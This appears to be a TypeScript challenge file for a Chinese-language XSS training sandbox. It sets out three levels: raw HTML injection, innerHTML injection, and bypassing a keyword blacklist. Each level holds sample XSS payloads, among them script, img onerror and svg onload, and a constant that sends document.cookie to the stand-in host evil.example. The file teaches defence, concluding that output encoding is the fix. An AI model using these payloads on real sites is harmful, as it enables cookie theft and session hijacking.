import type { SinkKind } from './sandbox'

export interface Challenge {
  id: string
  title: string
  /** 這一關的網站是怎麼處理留言的 */
  brief: string
  sink: SinkKind
  /** 顯示在伺服器上的一句話（它怎麼處理留言） */
  serverNote: string
  /** 過關目標 */
  goal: string
  /** 模擬網站的輸入過濾（讓使用者體驗繞過黑名單） */
  filter?: (s: string) => string
  /** 可以一鍵填入留言框的範例 */
  samples: { label: string; code: string; note: string }[]
  /** 一種可行的解法 */
  solution: string
  /** 沒有任何程式執行時的提示 */
  hint: string
  /** 這一關想傳達的重點 */
  lesson: string
}

const STEAL = `new Image().src='https://evil.example/c?'+document.cookie`

export const CHALLENGES: Challenge[] = [
  {
    id: 'basic',
    title: '原樣放進 HTML',
    brief: '這個論壇會把留言原封不動地接進頁面的 HTML。',
    sink: 'html',
    serverNote: '留言原樣放進 HTML',
    goal: '讓小美的瀏覽器執行你的程式：先讓它跳出 alert，再試著把 cookie 送到 evil.example。',
    samples: [
      { label: '跳出 alert', code: `<script>alert('這個頁面被我控制了')</script>`, note: '最基本的確認：程式真的跑起來了' },
      { label: '讀出 cookie', code: `<script>alert(document.cookie)</script>`, note: '以 forum.example 的身分讀取 cookie' },
      { label: '偷走 cookie', code: `<script>${STEAL}</script>`, note: '把 cookie 送到攻擊者的主機' },
    ],
    solution: `<script>${STEAL}</script>`,
    hint: '這一關沒有任何過濾：試試看直接留一個 <script> 標籤。',
    lesson: '只要「使用者輸入」被當成 HTML 的一部分，<script> 就會被執行。這就是儲存型／反射型 XSS 的核心。',
  },
  {
    id: 'innerhtml',
    title: 'innerHTML：<script> 失效',
    brief: '網站改版了：留言改由前端的 JavaScript 用 innerHTML 寫進頁面。',
    sink: 'innerHTML',
    serverNote: '前端用 innerHTML 顯示留言',
    goal: '用 innerHTML 插入的 <script> 不會執行。改用「會觸發事件的標籤」讓程式跑起來。',
    samples: [
      { label: '<script>（沒用）', code: `<script>alert(1)</script>`, note: 'innerHTML 不會執行 <script>，可以先試試看確認' },
      { label: 'img onerror', code: `<img src=x onerror="alert(document.cookie)">`, note: '圖片載入失敗 → 觸發 onerror' },
      { label: 'svg onload', code: `<svg onload="${STEAL}">`, note: 'SVG 載入完成 → 觸發 onload' },
    ],
    solution: `<img src=x onerror="${STEAL}">`,
    hint: '<script> 在這裡沒用。試試 <img src=x onerror="…">：圖片載入失敗時會執行 onerror。',
    lesson: '「擋掉 <script>」擋不住 XSS。瀏覽器有上百種事件處理器（onerror、onload、onfocus…），每一個都能執行程式。',
  },
  {
    id: 'blacklist',
    title: '繞過黑名單',
    brief: '網站學乖了：存進去之前，會先把留言裡的 "script" 和 "onerror" 刪掉。',
    sink: 'html',
    serverNote: '先刪掉 script、onerror',
    filter: (s) => s.replace(/script/gi, '').replace(/onerror/gi, ''),
    goal: '即使 "script" 和 "onerror" 都被刪掉，還是有辦法讓程式執行。找出它漏掉的那一個。',
    samples: [
      { label: '<script>（被刪）', code: `<script>alert(1)</script>`, note: '"script" 被刪掉 → 剩下無害的文字' },
      { label: 'onerror（被刪）', code: `<img src=x onerror="alert(1)">`, note: '"onerror" 也被刪掉了' },
      { label: 'svg onload', code: `<svg onload="alert(document.cookie)">`, note: '它沒有過濾 onload' },
      { label: '偷走 cookie', code: `<svg onload="${STEAL}">`, note: '同一招，改成把 cookie 送出去' },
    ],
    solution: `<svg onload="${STEAL}">`,
    hint: '看看小美那邊的 Elements：你的留言被刪掉了哪些字？換一個沒被列進黑名單的事件，例如 onload。',
    lesson: '黑名單（把壞東西列出來刪掉）永遠列不完。正解是輸出編碼：打開「網站防禦」再送一次同樣的內容看看。',
  },
]
